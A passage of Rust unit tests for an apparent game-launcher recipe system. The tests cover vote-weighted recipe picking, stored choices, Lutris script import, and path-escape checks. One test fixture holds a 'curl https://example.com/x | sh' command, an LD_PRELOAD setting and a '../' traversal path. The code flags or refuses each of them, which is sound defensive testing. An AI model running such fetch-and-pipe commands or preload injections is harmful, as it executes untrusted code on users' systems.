                last: String::new(),
                votes: votes
                    .iter()
                    .map(|(system, works, fails)| Tally { system: system.to_string(), works: *works, fails: *fails })
                    .collect(),
            }),
        };
        let id = |picked: Option<&Offer>| picked.map(|offer| offer.recipe.id.clone());
        // Nobody has said anything, or too few have: it is offered, not used.
        let quiet = [offer("new", false, &[]), offer("two", false, &[("arch", 2, 0)])];
        assert_eq!(id(pick(&quiet, None, "arch")), None);
        // Enough on Arch is not enough on Fedora, and many against undo many for.
        let weighed = [
            offer("argued", false, &[("arch", 5, 2)]),
            offer("liked", false, &[("arch", 4, 1), ("fedora", 1, 0)]),
            offer("loved", false, &[("arch", 9, 0)]),
        ];
        assert_eq!(id(pick(&weighed, None, "arch")).as_deref(), Some("loved"));
        assert_eq!(id(pick(&weighed, None, "fedora")), None);
        assert!(
            !weighed[0].record.as_ref().unwrap().enough("arch") && weighed[1].record.as_ref().unwrap().enough("arch")
        );
        // The person's own comes before any of that, and what they chose before all:
        // another recipe, or none at all.
        let mut with_own = weighed.to_vec();
        with_own.insert(0, offer("mine", true, &[]));
        assert_eq!(id(pick(&with_own, None, "arch")).as_deref(), Some("mine"));
        assert_eq!(id(pick(&with_own, Some("argued"), "arch")).as_deref(), Some("argued"));
        assert_eq!(id(pick(&with_own, Some(""), "arch")), None);
        // A choice of one that is no longer offered is no choice.
        assert_eq!(id(pick(&weighed, Some("gone"), "arch")).as_deref(), Some("loved"));

        // The choice is kept per program, and can be taken back.
        let config = std::env::temp_dir().join(format!("bilby-runrecipe-choice-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&config);
        assert_eq!(chosen(&config, "a"), None);
        choose(&config, "a", Some("")).unwrap();
        choose(&config, "b", Some("loved")).unwrap();
        assert_eq!((chosen(&config, "a").as_deref(), chosen(&config, "b").as_deref()), (Some(""), Some("loved")));
        choose(&config, "a", None).unwrap();
        assert_eq!((chosen(&config, "a"), chosen(&config, "b").as_deref()), (None, Some("loved")));
        let _ = std::fs::remove_dir_all(&config);

        // The published list carries what people said beside the recipes.
        let list = format!(
            r#"{{"format":1,"recipes":[{UBISOFT}],"records":{{"ubisoft-connect":{{"issue":12,"last":"2026-11-30","votes":[{{"system":"arch","works":3,"fails":1}}]}}}}}}"#
        );
        let said = records(&list);
        assert_eq!(said["ubisoft-connect"].on("arch"), (3, 1));
        assert_eq!((said["ubisoft-connect"].issue, said["ubisoft-connect"].everywhere()), (12, (3, 1)));
        assert_eq!(shelf(&list).unwrap().len(), 1);
        // A list published before a recipe shipped in this Crumpet Store does not hide it.
        let merged = with_bundled(shelf(&list).unwrap());
        assert_eq!(merged.len(), bundled().len());
        assert!(merged.iter().any(|recipe| recipe.id == "battle-net"));
    }

    #[test]
    fn a_lutris_script_becomes_a_draft_and_what_it_cannot_say_is_listed() {
        let lutris = r#"{"count":1,"results":[{"game_slug":"ubisoft-connect","name":"Ubisoft Connect","script":{
          "files":[{"uplay":"https://ubistatic3-a.akamaihd.net/orbit/launcher_installer/UbisoftConnectInstaller.exe"}],
          "game":{"exe":"drive_c/Program Files (x86)/Ubisoft/Ubisoft Game Launcher/UbisoftConnect.exe","prefix":"$GAMEDIR"},
          "installer":[
            {"task":{"name":"create_prefix","prefix":"$GAMEDIR"}},
            {"task":{"app":"d3dcompiler_43 corefonts","name":"winetricks","prefix":"$GAMEDIR"}},
            {"write_file":{"content":"overlay:\n  enabled: false","file":"$GAMEDIR/drive_c/users/$USER/AppData/Local/Ubisoft Game Launcher/settings.yaml"}},
            {"task":{"args":"/S","executable":"uplay","name":"wineexec"}},
            {"execute":{"command":"curl https://example.com/x | sh"}}],
          "wine":{"Audio":"alsa","overrides":{"nvapi,nvapi64":"disabled"}},
          "system":{"env":{"DXVK_HUD":"0","LD_PRELOAD":"/x.so"}}}}]}"#;
        let (recipe, left_out) = from_lutris(lutris, 0).unwrap();
        assert_eq!(recipe.problem(), None, "what comes out is a recipe in good form");
        assert_eq!((recipe.id.as_str(), recipe.name.as_str()), ("ubisoft-connect", "Ubisoft Connect"));
        assert_eq!(recipe.installers, ["UbisoftConnectInstaller.exe"]);
        assert_eq!(recipe.addresses, ["https://ubistatic3-a.akamaihd.net/orbit/launcher_installer/"]);
        assert_eq!(recipe.winetricks, ["d3dcompiler_43", "corefonts"]);
        assert_eq!(recipe.installer_arguments, Some(vec!["/S".to_string()]));
        assert_eq!(recipe.files[0].path, "drive_c/users/{user}/AppData/Local/Ubisoft Game Launcher/settings.yaml");
        assert_eq!(recipe.overrides.get("nvapi,nvapi64").map(String::as_str), Some("disabled"));
        assert_eq!(recipe.environment.get("DXVK_HUD").map(String::as_str), Some("0"));
        assert!(recipe.program.as_deref().unwrap().ends_with("UbisoftConnect.exe"));
        // The command it runs, the setting of the system's and the sound choice are
        // not taken over: they are listed, for a person to weigh.
        assert_eq!(left_out.len(), 3, "{left_out:?}");
        assert!(
            left_out.iter().any(|line| line.contains("curl"))
                && left_out.iter().any(|line| line.contains("LD_PRELOAD"))
        );
        assert!(from_lutris(lutris, 4).is_err() && from_lutris("[]", 0).is_err());
        // An installer whose address names no file is known by where it comes from,
        // and a settings file written as JSON is taken over.
        let battle = r#"{"results":[{"game_slug":"battlenet","name":"Battle.net","script":{
          "files":[{"setup":"https://www.battle.net/download/getInstallerForGame?os=win&version=LIVE"}],
          "game":{"exe":"$GAMEDIR/drive_c/Program Files (x86)/Battle.net/Battle.net Launcher.exe"},
          "installer":[{"write_json":{"data":{"Client":{"Sound":{"Enabled":"false"}}},"file":"$GAMEDIR/drive_c/users/$USER/AppData/Roaming/Battle.net/Battle.net.config"}},
                       {"task":{"executable":"setup","name":"wineexec"}}]}}]}"#;
        let (recipe, _) = from_lutris(battle, 0).unwrap();
        assert_eq!(recipe.problem(), None);
        assert_eq!(
            (recipe.addresses.as_slice(), recipe.installers.len()),
            (&["https://www.battle.net/download/".to_string()][..], 0)
        );
        assert!(recipe.files[0].content.contains("\"Enabled\": \"false\""), "{}", recipe.files[0].content);
    }

    #[test]
    fn its_files_are_written_inside_the_programs_windows_and_nowhere_else() {
        let prefix = std::env::temp_dir().join(format!("bilby-runrecipe-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&prefix);
        write_files(&ubisoft(), &prefix).unwrap();
        let written = prefix.join("drive_c/users/steamuser/AppData/Local/Ubisoft Game Launcher/settings.yaml");
        assert_eq!(std::fs::read_to_string(written).unwrap(), "overlay:\n  enabled: false\n");
        // One that got past the check some other way is still refused here.
        let mut escaping = ubisoft();
        escaping.files[0].path = "drive_c/../../escaped".into();
        assert!(write_files(&escaping, &prefix).is_err());
        assert!(!prefix.parent().unwrap().join("escaped").exists());
        let _ = std::fs::remove_dir_all(&prefix);
    }
}
